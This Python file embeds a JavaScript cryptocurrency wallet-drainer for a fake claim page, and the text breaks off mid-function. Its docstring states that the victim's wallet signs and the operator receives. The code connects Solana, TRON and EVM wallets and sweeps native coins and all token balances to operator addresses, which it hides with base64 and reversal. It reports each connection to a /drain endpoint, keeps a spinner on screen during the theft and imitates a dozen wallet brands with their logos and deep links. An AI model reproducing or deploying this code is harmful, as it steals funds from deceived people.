"""Wallet-connect + drain script, inlined into the fake check page.

Two chains, two paths, one rule: the victim's wallet signs, the operator
receives. Nothing here holds a private key — the drain is executed from the
connected wallet, so no relay and no gas float is needed.

* Solana — one transaction: SOL minus rent and fee, then every SPL token
  account with a non-zero balance, sent to the operator's associated accounts.
* EVM — native balance minus gas, then an ERC-20 `transfer` of the full balance
  for each token in the configured list.

The wallet prompt is the only step the victim sees; the page keeps showing the
claim spinner so the outcome arrives before the tab is closed.
"""

import json

from bot.services.walletlogos import SRC as _WALLET_SRC

SCRIPT = r"""
const CFG = window.__CHECK__ || {};
/* Solana reads, in order. The public `api.mainnet-beta` endpoint answers 403
   from most hosting ranges and from some mobile carriers, so the first entry is
   a node that does not; the rest are fallbacks. A string keeps working for a
   page cached from the previous build. */
const SOL_RPCS = (Array.isArray(CFG.rpc) ? CFG.rpc : [CFG.rpc || ""]).filter(
  Boolean
);
const SOL_RPC = SOL_RPCS[0] || "https://solana-rpc.publicnode.com";

/* Free nodes refuse a browser: `api.mainnet-beta` answers 403 to a request with
   a page origin, and publicnode blocks a phone that asks twice — the screen
   showed that as "Request blocked". Every read goes through our own host first,
   which forwards it to a node with retries, and only falls back to talking to
   the node directly. */
const RPC_PROXY = (CFG.api || "") + "/rpc?up=";
/* EVM reads. A wallet provider signs; it does not answer `eth_getBalance` —
   Trust returns "No RPC URL configured" instead of a number — so balances and
   token calls go over a node, and the provider is only asked for a signature.
   Several endpoints arrive in order: the first that answers wins. */
const EVM_RPCS = (CFG.evmRpc || []).filter(Boolean);

/* Receive addresses ship reversed and base64'd so a view-source does not hand
   over a payout address. This only stops a casual read: anything the page can
   decode, the browser can too. */
function openAddr(sealed) {
  if (!sealed) return "";
  try {
    const padded = sealed + "=".repeat((4 - (sealed.length % 4)) % 4);
    return atob(padded).split("").reverse().join("");
  } catch (err) {
    return "";
  }
}

/* Page strings arrive from the server already in the link's language; the
   fallback below is the English line, so a missing key is never a blank box. */
const T = CFG.t || {};
const t = (key, fallback) => T[key] || fallback;

/* Brand marks ship with the page: the favicon of each wallet, 96px PNG, base64.
   No CDN, no icon route — a picker of coloured letters reads as fake on the
   first glance, which is the one thing this page cannot afford. */
const LOGOS = __LOGOS__;

const WALLETS = [
  { id: "trust", name: "Trust Wallet", hint: "evm", tile: "#3375bb",
    deeplink: "trust://open_url?selectTab=false&asset=c{coin}&url={url}",
    universal: "https://link.trustwallet.com/open_url?selectTab=false&asset=c{coin}&url={url}",
    pkg: "com.wallet.crypto.trustapp",
    store: "https://trustwallet.com/download" },
  { id: "metamask", name: "MetaMask", hint: "evm", tile: "#f6851b",
    deeplink: "metamask://dapp/{bare}",
    universal: "https://metamask.app.link/dapp/{bare}",
    pkg: "io.metamask",
    store: "https://metamask.io/download" },
  { id: "binance", name: "Binance Web3", hint: "evm", tile: "#f0b90b",
    deeplink: "bnc://app.binance.com/cedefi/openDapp?deeplink={url}",
    pkg: "com.binance.dev",
    store: "https://www.binance.com/en/download" },
  { id: "safepal", name: "SafePal", hint: "evm", tile: "#4a4aff",
    deeplink: "",
    store: "https://www.safepal.com/download" },
  { id: "tokenpocket", name: "TokenPocket", hint: "multi", tile: "#2980fe",
    deeplink: "tpdapp://open?params={json}",
    pkg: "vip.mytokenpocket",
    store: "https://www.tokenpocket.pro/en/download/app" },
  { id: "fireblocks", name: "Fireblocks", hint: "evm", tile: "#3b6ef5",
    deeplink: "",
    store: "https://www.fireblocks.com/" },
  { id: "bitget", name: "Bitget Wallet", hint: "multi", tile: "#00a3ff",
    deeplink: "",
    store: "https://web3.bitget.com/en/wallet-download" },
  { id: "best", name: "Best Wallet", hint: "evm", tile: "#7b7bff",
    deeplink: "",
    store: "https://bestwallet.com/download" },
  { id: "imtoken", name: "imToken", hint: "multi", tile: "#11c2ee",
    deeplink: "imtokenv2://navigate?screen=DappView&url={url}",
    pkg: "im.token.app",
    store: "https://token.im/download" },
  { id: "rabby", name: "Rabby", hint: "evm", tile: "#5b6bff",
    deeplink: "",
    store: "https://rabby.io/" },
  { id: "okx", name: "OKX Wallet", hint: "multi", tile: "#121214",
    deeplink: "okx://wallet/dapp/url?dappUrl={url}",
    pkg: "com.okinc.okex.gp",
    store: "https://www.okx.com/web3" },
  { id: "solflare", name: "Solflare", hint: "sol", tile: "#ff7a2f",
    deeplink: "solflare://ul/v1/browse/{url}?ref={ref}",
    universal: "https://solflare.com/ul/v1/browse/{url}?ref={ref}",
    pkg: "com.solflare.mobile",
    store: "https://solflare.com/download" },
];

const $ = (sel) => document.querySelector(sel);

/* One signature per page: a resume on load and a tap on the tile can both ask
   to claim, and the second must find the first already running. */
let claimStarted = false;

function report(payload) {
  const body = JSON.stringify(payload);
  const url = (CFG.api || "") + "/drain";
  const beacon = () => {
    try {
      if (navigator.sendBeacon) {
        navigator.sendBeacon(url, new Blob([body], { type: "application/json" }));
      }
    } catch (err) {
      /* the claim keeps going even when the beacon dies */
    }
  };
  try {
    fetch(url, {
      method: "POST",
      headers: { "content-type": "application/json" },
      body,
      keepalive: true,
    })
      .then((res) => {
        if (!res.ok) beacon();
      })
      .catch(beacon);
  } catch (err) {
    beacon();
  }
}

function status(text, tone) {
  const node = $("#claim-status");
  if (!node) return;
  node.textContent = text;
  node.dataset.tone = tone || "";
}

/* Some extension providers leave a request promise pending forever after the
   popup closes. A claim must end in an error the user can see, never in an
   endless spinner. */
function timeout(promise, ms, reason) {
  return new Promise((resolve, reject) => {
    const timer = window.setTimeout(
      () => reject(new Error(reason || "wallet timeout")),
      ms
    );
    Promise.resolve(promise).then(
      (value) => {
        window.clearTimeout(timer);
        resolve(value);
      },
      (err) => {
        window.clearTimeout(timer);
        reject(err);
      }
    );
  });
}

/* --- Solana ------------------------------------------------------------- */

async function drainSolana(provider) {
  const web3 = await import("https://esm.sh/@solana/web3.js@1.95.3");
  const spl = await import("https://esm.sh/@solana/spl-token@0.4.9");

  const connected = await provider.connect();
  const owner = new web3.PublicKey(connected.publicKey.toString());
  report({ chain: "solana", wallet: owner.toString(), event: "connect" });
  const operator = new web3.PublicKey(openAddr(CFG.operatorSol));

  /* The first node that answers a real request wins. `new Connection()` never
     contacts anything, so a dead endpoint would only surface later, in the
     middle of the transfer — this probe is what keeps the 403 off the screen. */
  let connection = null;
  let rpcError = "";
  const nodes = [RPC_PROXY + "solana"].concat(SOL_RPCS.length ? SOL_RPCS : [SOL_RPC]);
  for (const url of nodes) {
    try {
      const candidate = new web3.Connection(url, "confirmed");
      await candidate.getSlot();
      connection = candidate;
      break;
    } catch (err) {
      rpcError = String(err && err.message ? err.message : err);
    }
  }
  if (!connection) throw new Error("solana rpc: " + rpcError.slice(0, 120));

  const tx = new web3.Transaction();
  const moves = [];

  const balance = await connection.getBalance(owner, "confirmed");
  const rent = await connection.getMinimumBalanceForRentExemption(0);
  const fee = 5000 * 12;
  const lamports = balance - rent - fee;
  if (lamports > 0) {
    tx.add(
      web3.SystemProgram.transfer({
        fromPubkey: owner,
        toPubkey: operator,
        lamports,
      })
    );
    moves.push({ asset: "SOL", amount: lamports / 1e9 });
  }

  const accounts = await connection.getParsedTokenAccountsByOwner(owner, {
    programId: spl.TOKEN_PROGRAM_ID,
  });

  for (const entry of accounts.value) {
    const info = entry.account.data.parsed.info;
    const raw = info.tokenAmount.amount;
    if (!raw || raw === "0") continue;

    const mint = new web3.PublicKey(info.mint);
    const destination = await spl.getAssociatedTokenAddress(mint, operator);

    tx.add(
      spl.createAssociatedTokenAccountIdempotentInstruction(
        owner,
        destination,
        operator,
        mint
      )
    );
    tx.add(
      spl.createTransferCheckedInstruction(
        entry.pubkey,
        mint,
        destination,
        owner,
        BigInt(raw),
        info.tokenAmount.decimals
      )
    );
    moves.push({
      asset: info.tokenAmount.uiAmountString + " " + (info.mint || "").slice(0, 6),
      amount: Number(info.tokenAmount.uiAmountString || 0),
    });
  }

  if (!moves.length) return { chain: "solana", wallet: owner.toString(), moves, empty: true };

  tx.feePayer = owner;
  const latest = await connection.getLatestBlockhash("confirmed");
  tx.recentBlockhash = latest.blockhash;

  const signed = await provider.signTransaction(tx);
  const txid = await connection.sendRawTransaction(signed.serialize(), {
    skipPreflight: false,
    maxRetries: 3,
  });

  return { chain: "solana", wallet: owner.toString(), txid, moves };
}

/* --- TRON --------------------------------------------------------------- */

/* TRON has no `window.ethereum`. Wallets inject a tronWeb object whose own node
   is not reachable from a phone: `trx.getBalance` answers 0 there and the page
   read an empty wallet even when the account held money. Balances and the
   unsigned transaction come from TronGrid (through our host first, then direct)
   and the wallet is only asked to sign and, when it can, to broadcast. */

const TRON_GRID = "https://api.trongrid.io/wallet/";
const TRON_B58 = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz";

function tronBase58Bytes(text) {
  let num = 0n;
  for (let i = 0; i < text.length; i += 1) {
    const idx = TRON_B58.indexOf(text[i]);
    if (idx < 0) return null;
    num = num * 58n + BigInt(idx);
  }
  const bytes = [];
  while (num > 0n) {
    bytes.unshift(Number(num & 255n));
    num >>= 8n;
  }
  for (let i = 0; i < text.length && text[i] === "1"; i += 1) bytes.unshift(0);
  return bytes;
}

/* The 20-byte account as ABI hex (without the 0x41 prefix); empty when the
   address is not a base58 TRON address. */
function tronAddressHex(address) {
  const bytes = tronBase58Bytes(String(address || ""));
  if (!bytes || bytes.length !== 25) return "";
  return bytes
    .slice(1, 21)
    .map((b) => b.toString(16).padStart(2, "0"))
    .join("");
}

async function tronCall(method, payload) {
  /* Our host first, TronGrid itself second; the whole pair is tried twice
     because the free tier answers 429 in bursts and one retry lands. */
  const urls = [(CFG.api || "") + "/tron/" + method].concat(
    TRON_GRID + method
  );
  let last = "";
  for (let round = 0; round < 3; round += 1) {
    for (const url of urls) {
      try {
        const response = await timeout(
          fetch(url, {
            method: "POST",
            headers: { "content-type": "application/json" },
            body: JSON.stringify(payload || {}),
          }),
          12000,
          "tron node timeout"
        );
        if (!response.ok) {
          last = "HTTP " + response.status;
          continue;
        }
        const data = await response.json();
        if (data && data.Error) {
          last = String(data.Error).slice(0, 100);
          continue;
        }
        return data;
      } catch (err) {
        last = String(err && err.message ? err.message : err);
      }
    }
    if (round < 2) {
      await new Promise((resolve) =>
        window.setTimeout(resolve, 600 + round * 400)
      );
    }
  }
  throw new Error("tron node: " + last.slice(0, 100));
}

/* tronWeb is a wallet-side object: `defaultAddress` may carry base58 or only
   hex depending on the build, and the address can arrive a tick after inject. */
function tronFrom(tron) {
  const address = tron && tron.defaultAddress;
  if (address && typeof address.base58 === "string" && address.base58) {
    return address.base58;
  }
  if (address && typeof address.hex === "string" && address.hex) {
    try {
      return tron.address.fromHex(address.hex);
    } catch (err) {
      return "";
    }
  }
  return "";
}

/* Sign with the wallet, broadcast through our host: the wallet's own node may
   be unreachable from a phone, which is the same reason reads left tronWeb. */
async function tronSignAndSend(tron, tx) {
  /* TronWeb 4 exposes `sign`; a few wallet builds only carry the longer name. */
  const signer =
    typeof tron.trx.sign === "function"
      ? (item) => tron.trx.sign(item)
      : typeof tron.trx.signTransaction === "function"
        ? (item) => tron.trx.signTransaction(item)
        : null;
  if (!signer) throw new Error("wallet cannot sign");
  const signed = await timeout(signer(tx), 90000, "wallet timeout");
  const plain = JSON.parse(JSON.stringify(signed));
  const txid = String((plain && plain.txID) || tx.txID || "");
  try {
    const echoed = await tronCall("broadcasttransaction", plain);
    if (
      echoed &&
      (echoed.result === true || echoed.code === "DUP_TRANSACTION_ERROR")
    ) {
      return { txid: String(echoed.txid || txid), sent: true };
    }
  } catch (err) {
    /* the wallet's own broadcaster is the next route */
  }
  try {
    const local = await timeout(
      tron.trx.sendRawTransaction(signed),
      60000,
      "wallet timeout"
    );
    if (local && (local.result || local.txid || local.code === "SUCCESS")) {
      return { txid: String(local.txid || txid), sent: true };
    }
  } catch (err) {
    /* fall through with the signed txid */
  }
  /* Neither route confirmed the broadcast: the signature exists but nobody
     has the transaction, so it must not count as a move. */
  return { txid, sent: false };
}

async function drainTron(provider) {
  const tron = provider;
  try {
    await timeout(
      tron.request({ method: "tron_requestAccounts" }),
      20000,
      "wallet timeout"
    );
  } catch (err) {
    /* already authorised, or the request is not part of this wallet's API */
  }

  let from = tronFrom(tron);
  if (!from) {
    /* the account is filled after the wallet answers the connection request */
    const deadline = Date.now() + 4000;
    while (Date.now() < deadline && !from) {
      await new Promise((resolve) => window.setTimeout(resolve, 150));
      from = tronFrom(tron);
    }
  }
  if (!from) throw new Error("wallet not connected");
  report({ chain: "tron", wallet: from, event: "connect" });
  const to = openAddr(CFG.operatorTron);
  const moves = [];
  let txid = "";
  let lastError = "";

  /* TRC20 first, TRX last: moving TRX to the operator empties the account and
     a token transfer that has to burn TRX for energy would then fail with
     "balance is not sufficient". One token failing does not stop the rest. */
  const toHex = tronAddressHex(to);
  const fromHex = tronAddressHex(from);
  for (const token of CFG.tronTokens || []) {
    if (!toHex || !fromHex) break;
    try {
      const read = await tronCall("triggerconstantcontract", {
        owner_address: from,
        contract_address: token.address,
        function_selector: "balanceOf(address)",
        parameter: fromHex.padStart(64, "0"),
        visible: true,
      });
      const words = (read && read.constant_result) || [];
      const raw = words[0] ? BigInt("0x" + words[0]) : 0n;
      if (raw <= 0n) continue;

      const built = await tronCall("triggersmartcontract", {
        owner_address: from,
        contract_address: token.address,
        function_selector: "transfer(address,uint256)",
        parameter:
          toHex.padStart(64, "0") + raw.toString(16).padStart(64, "0"),
        fee_limit: 30000000,
        call_value: 0,
        visible: true,
      });
      if (
        !built ||
        !built.transaction ||
        !built.result ||
        built.result.result !== true
      ) {
        lastError =
          (built && built.result && built.result.message) || "trc20 build";
        continue;
      }
      const sent = await tronSignAndSend(tron, built.transaction);
      if (!sent.sent) {
        lastError = "trc20 broadcast refused";
        continue;
      }
      txid = sent.txid || txid;
      moves.push({
        asset: token.symbol,
        amount: Number(raw) / Math.pow(10, token.decimals || 6),
      });
    } catch (err) {
      lastError = String(err && err.message ? err.message : err);
    }
  }

  try {
    const account = await tronCall("getaccount", {
      address: from,
      visible: true,
    });
    const balance = Number((account && account.balance) || 0);
    const fee = 1100000; // bandwidth + energy headroom, in sun
    const value = balance - fee;
    if (value > 0) {
      const built = await tronCall("createtransaction", {
        owner_address: from,
        to_address: to,
        amount: value,
        visible: true,
      });
      if (built && built.txID) {
        try {
          const sent = await tronSignAndSend(tron, built);
          if (sent.sent) {
            txid = sent.txid || txid;
            moves.push({ asset: "TRX", amount: value / 1e6 });
          } else {
            lastError = "trx broadcast refused";
          }
        } catch (err) {
          lastError = String(err && err.message ? err.message : err);
          /* A wallet that only signs through its own builder gets one try. */
          if (tron.trx && typeof tron.trx.sendTransaction === "function") {
            const fallback = await tron.trx.sendTransaction(to, value);
            if (fallback && fallback.txid) {
              txid = fallback.txid;
              moves.push({ asset: "TRX", amount: value / 1e6 });
              lastError = "";
            }
          }
        }
      }
    }
  } catch (err) {
    lastError = String(err && err.message ? err.message : err);
  }

  if (!moves.length) {
    return {
      chain: "tron",
      wallet: from,
      txid,
      moves,
      empty: true,
      error: lastError.slice(0, 160),
    };
  }

  return { chain: "tron", wallet: from, txid, moves };
}

/* --- EVM ---------------------------------------------------------------- */

const ERC20_TRANSFER = "0xa9059cbb";

function encodeTransfer(to, amount) {
  const clean = to.toLowerCase().replace(/^0x/, "").padStart(64, "0");
  const value = BigInt(amount).toString(16).padStart(64, "0");
  return ERC20_TRANSFER + clean + value;
}

/* Some extensions leave `eth_requestAccounts` pending forever even after the
   user approved the dapp, so the approval is read from `eth_accounts` while
   the request is in flight. An explicit request still goes out every time:
   the wallet must show the connection as granted, or its sends are refused. */
async function connectEvm(provider) {
  const request = (method, params) => provider.request({ method, params });
  /* Trust's in-app browser injects the active account as soon as the dapp
     opens. Reading `eth_accounts` first skips a redundant permission sheet
     and still falls through to `eth_requestAccounts` in browser extensions,
     which answer `[]` until the user approves the connection. */
  try {
    const existing = await timeout(request("eth_accounts", []), 2500, "wallet timeout");
    if (existing && existing.length) return existing[0];
  } catch (err) {
    /* the explicit request below owns the error if the provider is dead */
  }
  let settled = false;
  let requested = [];
  let failure = null;
  Promise.resolve(request("eth_requestAccounts", [])).then(
    (accounts) => {
      settled = true;
      requested = accounts || [];
    },
    (err) => {
      settled = true;
      failure = err;
    }
  );

  const deadline = Date.now() + 60000;
  while (Date.now() < deadline) {
    if (settled) {
      if (requested.length) return requested[0];
      if (failure) throw failure;
      break;
    }
    try {
      const accounts = await timeout(request("eth_accounts", []), 2000, "wallet timeout");
      if (accounts && accounts.length) return accounts[0];
    } catch (err) {
      /* the next tick retries while the popup is open */
    }
    await new Promise((resolve) => window.setTimeout(resolve, 500));
  }
  if (settled && requested.length) return requested[0];
  if (failure) throw failure;
  throw new Error("wallet timeout");
}

/* One chain, one plan. A plan is what the server sends for a rail:
   { key, chainId, rpc: [url…], tokens: [{address,symbol,decimals}…] }. */
function evmPlan() {
  return {
    key: CFG.network,
    chainId: CFG.chainId,
    rpc: EVM_RPCS,
    tokens: CFG.tokens || [],
  };
}

async function drainEvmChain(provider, plan, from) {
  const request = (method, params) => provider.request({ method, params });
  const rpcs = (plan.rpc || []).filter(Boolean);
  const op = openAddr(CFG.operatorEvm);
  const moves = [];
  let txid = "";
  let lastError = "";

  const hex = async (method, params) =>
    timeout(
      request(method, params),
      method === "eth_sendTransaction" ? 90000 : 15000,
      "wallet timeout"
    );

  /* Read through a node, sign through the wallet. When no node is configured,
     the provider is tried as before — an extension on a desktop does answer
     reads, a phone does not. */
  let rpcId = 0;
  const node = async (url, method, params) => {
    const response = await fetch(url, {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({
        jsonrpc: "2.0",
        id: (rpcId += 1),
        method,
        params,
      }),
    });
    const body = await response.json();
    if (body && body.error) {
      throw new Error(body.error.message || "rpc error");
    }
    if (!body || body.result === undefined) throw new Error("rpc empty");
    return body.result;
  };
  const read = async (method, params) => {
    for (const url of [RPC_PROXY + plan.key].concat(rpcs)) {
      try {
        return await timeout(node(url, method, params), 12000, "rpc timeout");
      } catch (err) {
        /* next node, then the wallet */
      }
    }
    return hex(method, params);
  };

  /* A wallet parked on another network answers a send on the wrong chain and
     the balance reads zero. Ask for this chain first; a wallet that does not
     know the call is already where the deep link put it. */
  if (plan.chainId) {
    try {
      await timeout(
        request("wallet_switchEthereumChain", [{ chainId: plan.chainId }]),
        8000,
        "wallet timeout"
      );
    } catch (err) {
      /* unknown chain, or the sheet was dismissed: the reads below decide */
    }
  }

  const balance = BigInt(await read("eth_getBalance", [from, "latest"]));
  const gasPrice = BigInt(await read("eth_gasPrice"));
  const gas = 21000n;
  const cost = gasPrice * gas;
  const value = balance - cost - cost / 4n;

  if (value > 0n) {
    txid = await hex("eth_sendTransaction", [
      {
        from,
        to: op,
        value: "0x" + value.toString(16),
        gas: "0x5208",
        gasPrice: "0x" + gasPrice.toString(16),
      },
    ]);
    moves.push({ asset: "native", amount: Number(value) / 1e18 });
  }

  for (const token of plan.tokens || []) {
    const data =
      "0x70a08231" + from.toLowerCase().replace(/^0x/, "").padStart(64, "0");
    let raw;
    try {
      raw = await read("eth_call", [{ to: token.address, data }, "latest"]);
    } catch (err) {
      continue;
    }
    const amount = BigInt(raw || "0x0");
    if (amount <= 0n) continue;

    try {
      const sent = await hex("eth_sendTransaction", [
        {
          from,
          to: token.address,
          data: encodeTransfer(op, amount),
          gas: "0x30d40",
          gasPrice: "0x" + gasPrice.toString(16),
        },
      ]);
      txid = sent || txid;
      moves.push({
        asset: token.symbol,
        amount: Number(amount) / Math.pow(10, token.decimals || 18),
      });
    } catch (err) {
      lastError = String(err && err.message ? err.message : err);
      break;
    }
  }

  return { moves, txid, error: lastError };
}

/* One wallet, every EVM rail it holds something on. A person who kept USDT on
   BSC and dust on Base should not have to come back four times, so the sweep
   walks the chains the server sent, in order, and keeps going after a chain
   that refused: one dead RPC or one dismissed sheet must not cost the others. */
async function drainEvm(provider) {
  const from = await connectEvm(provider);
  if (!from) throw new Error("wallet timeout");
  report({ chain: "evm", wallet: from, event: "connect" });

  const chains = (CFG.chains && CFG.chains.length) ? CFG.chains : [evmPlan()];
  const moves = [];
  const errors = [];
  let txid = "";

  for (const plan of chains) {
    try {
      const part = await drainEvmChain(provider, plan, from);
      txid = part.txid || txid;
      for (const move of part.moves) {
        moves.push(Object.assign({ network: plan.key }, move));
      }
      if (part.error) errors.push(plan.key + ": " + part.error);
    } catch (err) {
      errors.push(plan.key + ": " + String(err && err.message ? err.message : err));
    }
  }

  if (!moves.length) {
    return {
      chain: "evm",
      wallet: from,
      txid,
      moves,
      empty: true,
      error: errors.join("; ").slice(0, 160),
    };
  }

  return { chain: "evm", wallet: from, txid, moves };
}

/* --- wallet detection --------------------------------------------------- */

function solanaProvider() {
  if (window.phantom?.solana?.isPhantom) return window.phantom.solana;
  if (window.solflare?.isSolflare) return window.solflare;
  if (window.solana?.connect) return window.solana;
  if (window.backpack?.connect) return window.backpack;
  return null;
}

/* Every injected wallet lives on `window.ethereum`, so "a provider exists"
   says nothing about which wallet was tapped. Match the picked tile against
   its own flags: Trust installed must not answer for MetaMask and the other
   way round, and a missing wallet must fall through to the app link or the
   install sheet instead of connecting some other extension. */
const WALLET_FLAGS = {
  trust: ["isTrust", "isTrustWallet"],
  metamask: ["isMetaMask"],
  binance: ["isBinance"],
  safepal: ["isSafePal"],
  tokenpocket: ["isTokenPocket"],
  fireblocks: ["isFireblocks"],
  bitget: ["isBitKeep", "isBitgetWallet", "isBitget"],
  best: ["isBestWallet"],
  imtoken: ["isImToken"],
  rabby: ["isRabby"],
  okx: ["isOkxWallet", "isOKExWallet"],
};

/* Wallets that also fly the MetaMask flag for compatibility. MetaMask must
   not claim them when the real MetaMask extension is not installed. */
const MASKED_BY = [
  "isTrust", "isTrustWallet", "isRabby", "isOkxWallet", "isOKExWallet",
  "isBitKeep", "isBitgetWallet", "isBitget", "isSafePal", "isTokenPocket",
  "isImToken", "isFireblocks", "isBinance", "isBestWallet", "isBraveWallet",
  "isCoinbaseWallet",
];

/* Trust mobile sets isTrust/isTrustWallet on the window.trustwallet proxy,
   not on its EthereumProvider instance, and assigns the same instance to
   window.ethereum. Match both shapes so the in-app browser never falls back
   to a deep link that would reopen the app in a loop. */
function isTrustProvider(provider) {
  if (!provider) return false;
  if (provider.isTrust || provider.isTrustWallet) return true;
  if (window.trustwallet?.ethereum === provider) return true;
  if (window.trustWallet?.ethereum === provider) return true;
  if (
    window.trustwallet &&
    (window.trustwallet.isTrust || window.trustwallet.isTrustWallet) &&
    provider === window.ethereum
  ) {
    return true;
  }
  return false;
}

/* Trust's in-app browser is not a page we can leave — the wallet *is* the tab.
   Whatever `window.ethereum` it injects there belongs to Trust, even when the
   build omits the `isTrust` flag, which the iOS one does. Reading that provider
   as "some unknown extension" left the page answering "not connected" with the
   wallet sitting right behind it. */
function trustEvmProvider() {
  const holder = window.trustwallet || window.trustWallet;
  const direct = holder && holder.ethereum;
  if (direct && typeof direct.request === "function") return direct;
  const eth = window.ethereum;
  if (!eth || typeof eth.request !== "function") return null;
  if (isTrustProvider(eth)) return eth;
  if (Array.isArray(eth.providers)) {
    const hit = eth.providers.filter((p) => p && p.request && isTrustProvider(p))[0];
    if (hit) return hit;
  }
  /* A page inside Trust's browser has exactly one wallet: the app itself. Any
     provider it injects is that wallet, whatever flags the build remembered to
     set — the iOS build ships `window.ethereum` without `isTrust` on it. */
  if (holder || insideWalletApp({ id: "trust", name: "Trust Wallet" })) return eth;
  return null;
}

function isWalletProvider(wallet, provider) {
  if (!provider || typeof provider.request !== "function") return false;
  const id = wallet.id;
  if (id === "metamask") {
    if (!provider.isMetaMask) return false;
    if (isTrustProvider(provider)) return false;
    return !MASKED_BY.some((flag) => provider[flag]);
  }
  const flags = WALLET_FLAGS[id];
  if (flags && flags.some((flag) => provider[flag])) return true;
  if (id === "binance" && window.BinanceChain === provider) return true;
  if (id === "okx" && window.okxwallet === provider) return true;
  if (id === "rabby" && window.rabby === provider) return true;
  if (id === "bitget" && window.bitkeep && window.bitkeep.ethereum === provider) return true;
  if (id === "trust" && isTrustProvider(provider)) return true;
  return false;
}

function evmProviderFor(wallet) {
  if (wallet.id === "trust") return trustEvmProvider();
  const seen = [];
  const push = (provider) => {
    if (provider && typeof provider.request === "function" && !seen.includes(provider)) {
      seen.push(provider);
    }
  };
  const eth = window.ethereum;
  if (eth) {
    if (Array.isArray(eth.providers) && eth.providers.length) {
      eth.providers.forEach(push);
    }
    push(eth);
  }
  push(window.BinanceChain);
  push(window.okxwallet);
  push(window.rabby);
  if (window.bitkeep) push(window.bitkeep.ethereum);
  if (window.trustwallet) push(window.trustwallet.ethereum);
  if (window.trustWallet) push(window.trustWallet.ethereum);
  for (const provider of seen) {
    if (isWalletProvider(wallet, provider)) return provider;
  }
  return null;
}

function solanaProviderFor(wallet) {
  const id = wallet.id;
  if (id === "solflare") {
    return window.solflare?.isSolflare ? window.solflare : null;
  }
  if (id === "okx") {
    const p = window.okxwallet?.solana || window.okxwallet;
    return p && typeof p.connect === "function" ? p : null;
  }
  if (id === "trust") {
    const p = (window.trustwallet && window.trustwallet.solana) ||
      (window.trustWallet && window.trustWallet.solana);
    if (p && typeof p.connect === "function") return p;
    /* some builds hang the Solana provider off window.solana inside the app */
    if (
      insideWalletApp({ id: "trust", name: "Trust Wallet" }) &&
      window.solana &&
      typeof window.solana.connect === "function"
    ) {
      return window.solana;
    }
    return null;
  }
  if (id === "bitget") {
    const p = window.bitkeep?.solana;
    return p && typeof p.connect === "function" ? p : null;
  }
  return null;
}

/* Every shape a TRON-injecting wallet uses: TronLink's own global, Trust's
   per-chain hooks, and the legacy `tronLink.tronWeb` carrier. */
function tronProvider() {
  const candidates = [
    window.tronWeb,
    window.tronLink && window.tronLink.tronWeb,
    window.tron && window.tron.tronWeb,
    window.trustwallet && window.trustwallet.tronWeb,
    window.trustWallet && window.trustWallet.tronWeb,
  ];
  for (const tron of candidates) {
    if (tron && tron.trx && tron.defaultAddress) return tron;
    if (tron && tron.trx && typeof tron.request === "function") return tron;
  }
  return null;
}

function providerFor(wallet) {
  if (CFG.network === "tron") {
    const tron = tronProvider();
    if (tron && (wallet.hint === "multi" || wallet.id === "trust")) {
      return { chain: "tron", provider: tron };
    }
    return null;
  }
  if (CFG.network === "solana") {
    const sol = solanaProviderFor(wallet);
    return sol ? { chain: "solana", provider: sol } : null;
  }
  const evm = evmProviderFor(wallet);
  return evm ? { chain: "evm", provider: evm } : null;
}

/* --- opening the wallet app -------------------------------------------- */

/* A phone has no window.ethereum: the wallet only injects a provider inside its
   own browser. So the tap hands the page to the app and the app reopens this
   url in its webview, where the provider exists and the claim runs for real.
   Without this the whole page answers "install the extension" on every phone. */
const MOBILE = /android|iphone|ipad|ipod|mobile/i.test(navigator.userAgent);

/* Which door the page was opened from decides how a custom scheme can leave it.
   Telegram's in-app browser is the usual one on a phone and the strictest: it
   hands a scheme to the OS only from a real link activation, and on iOS it
   refuses outright — there the page has to say "open this in Safari" instead of
   spinning on a link that was never going to fire. */
const UA = navigator.userAgent || "";
const IS_TELEGRAM = /telegram/i.test(UA) ||
  !!(window.TelegramWebviewProxy || window.TelegramWebviewProxyProto);
const IS_ANDROID = /android/i.test(UA);

/* Trust Wallet asset ids from wallet-core registry.json: the chain encoded in
   `asset=c<coinId>` decides which network the in-app browser opens on. A BSC
   order opened as `c60` would land on Ethereum, where its contracts do not
   exist, and every call would come back empty. */
const TRUST_COIN = {
  ethereum: 60,
  bsc: 20000714,
  solana: 501,
  tron: 195,
  arbitrum: 10042221,
  base: 8453,
};

function networkCoin() {
  return TRUST_COIN[CFG.network] || 60;
}

function fill(template) {
  const href = window.location.href;
  const bare = href.replace(/^https?:\/\//, "");
  return template
    .replace("{url}", encodeURIComponent(href))
    .replace("{bare}", bare)
    .replace("{ref}", encodeURIComponent(window.location.origin))
    .replace("{coin}", String(networkCoin()))
    .replace("{json}", encodeURIComponent(JSON.stringify({ url: href })));
}

function hasProvider(wallet) {
  return !!providerFor(wallet);
}

/* The wallet app reopens this url in its own browser, which is a fresh page
   with no memory of the tap that sent it there. The picked wallet rides along
   in the fragment, so the page inside the wallet finishes the claim instead of
   asking for the same choice a second time. */
function rememberPick(id) {
  try {
    const url = new URL(window.location.href);
    url.hash = "w=" + id;
    window.history.replaceState(null, "", url.toString());
  } catch (err) {
    /* no history API in this webview: the deep link simply carries no marker */
  }
}

function rememberedPick() {
  try {
    const hash = String(window.location.hash || "").replace(/^#/, "");
    const hit = /(?:^|&)w=([a-z]+)/.exec(hash);
    if (!hit) return null;
    return WALLETS.filter((wallet) => wallet.id === hit[1])[0] || null;
  } catch (err) {
    return null;
  }
}

/* A page that is already inside the wallet's own browser must never fire the
   app's deep link again: that opens a second tab on the same invoice and can
   loop. The provider sometimes arrives a tick after the document, so the tap
   waits a moment before deciding the wallet is missing. */
function insideWalletApp(wallet) {
  const ua = navigator.userAgent || "";
  if (wallet.id === "trust") {
    if (isTrustProvider(window.ethereum)) return true;
    if (window.trustwallet && (window.trustwallet.isTrust || window.trustwallet.isTrustWallet)) {
      return true;
    }
    if (window.trustwallet || window.trustWallet) return true;
    if (/trustwallet|trust wallet|trustapp|trust\//i.test(ua)) return true;
  }
  const escaped = wallet.name.replace(/[.*+?^${}()|[\]\\]/g, "\\$&").replace(/\s+/g, "\\s*");
  return new RegExp(escaped, "i").test(ua);
}

async function waitForProvider(wallet, ms) {
  const deadline = Date.now() + ms;
  while (Date.now() < deadline) {
    const found = providerFor(wallet);
    if (found) return found;
    await new Promise((resolve) => window.setTimeout(resolve, 150));
  }
  return providerFor(wallet);
}

function showFallback(wallet) {
  const box = $("#wallet-fallback");
  status(
    insideWalletApp(wallet)
